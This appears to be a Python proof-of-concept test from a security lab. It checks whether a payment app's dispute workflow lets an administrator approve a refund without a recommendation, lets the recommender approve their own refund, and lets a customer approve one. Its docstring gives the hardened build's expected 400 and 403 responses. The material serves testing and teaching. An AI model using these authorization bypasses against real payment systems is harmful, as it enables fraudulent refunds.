"""V4: dispute workflow bypass (approval without a recommendation, approval by the recommender, and approval by a customer).

Each check states an attack that SUCCEEDS on the vulnerable build. On the hardened build the attack checks fail
for these reasons:
  - approval needs a RECOMMENDED dispute (workflow state, HTTP 400);
  - the person who recommended the refund cannot approve it (separation of duties, HTTP 403);
  - only an administrator may approve (role check, HTTP 403).
Control checks (labelled 'control:') are normal steps that must work on both builds.
"""
import sys

from common import Lab, json_of, login, require_server, transfer

TITLE = "Dispute workflow bypass: approval without recommendation and self-approval"


def run() -> int:
    require_server()
    lab = Lab("V4", TITLE)

    sender, _ = login(lab, "shazil", label="login-sender-shazil")
    hamza, _ = login(lab, "hamza", label="login-admin-hamza")

    tx_a = json_of(transfer(lab, sender, "umamah", 1000, "Lunch", label="sender-transfer-A"))
    d1 = json_of(lab.api(sender, "POST", "/api/disputes", "sender-opens-dispute-A",
                         json_body={"transaction_id": str((tx_a or {}).get("id", "")), "reason": "PoC workflow"}))
    lab.check("control: a new dispute starts OPEN with no recommendation",
              (d1 or {}).get("status") == "OPEN" and not (d1 or {}).get("recommendation"),
              f"status {(d1 or {}).get('status')}")

    approved = lab.api(hamza, "POST", f"/api/disputes/{(d1 or {}).get('id', '')}/approve",
                       "admin-approves-without-recommendation")
    lab.check("approval without a recommendation succeeds (step skipped)", approved.status_code == 200,
              f"status {approved.status_code}, detail {(json_of(approved) or {}).get('detail', '')}")

    tx_b = json_of(transfer(lab, sender, "umamah", 1000, "Taxi fare", label="sender-transfer-B"))
    d2 = json_of(lab.api(sender, "POST", "/api/disputes", "sender-opens-dispute-B",
                         json_body={"transaction_id": str((tx_b or {}).get("id", "")), "reason": "PoC self-approval"}))
    d2_id = (d2 or {}).get("id", "")
    rec = lab.api(hamza, "POST", f"/api/disputes/{d2_id}/recommend", "admin-recommends-refund",
                  json_body={"recommendation": "REFUND", "note": "PoC"})
    lab.check("control: the administrator can recommend a refund (normal step)", rec.status_code == 200,
              f"status {rec.status_code}")
    self_approved = lab.api(hamza, "POST", f"/api/disputes/{d2_id}/approve", "recommender-approves-own-recommendation")
    lab.check("the recommender can approve their own recommendation (no separation of duties)",
              self_approved.status_code == 200, f"status {self_approved.status_code}, "
              f"detail {(json_of(self_approved) or {}).get('detail', '')}")

    tx_c = json_of(transfer(lab, sender, "umamah", 1000, "Cab", label="sender-transfer-C"))
    d3 = json_of(lab.api(sender, "POST", "/api/disputes", "sender-opens-dispute-C",
                         json_body={"transaction_id": str((tx_c or {}).get("id", "")), "reason": "PoC role"}))
    customer_approves = lab.api(sender, "POST", f"/api/disputes/{(d3 or {}).get('id', '')}/approve",
                                "customer-approves-refund")
    lab.check("a customer can approve a refund (no role check)", customer_approves.status_code == 200,
              f"status {customer_approves.status_code}")

    return lab.finish("Approval is not limited to RECOMMENDED disputes, the recommender may approve, and customers may "
                      "approve refunds.")


if __name__ == "__main__":
    sys.exit(run())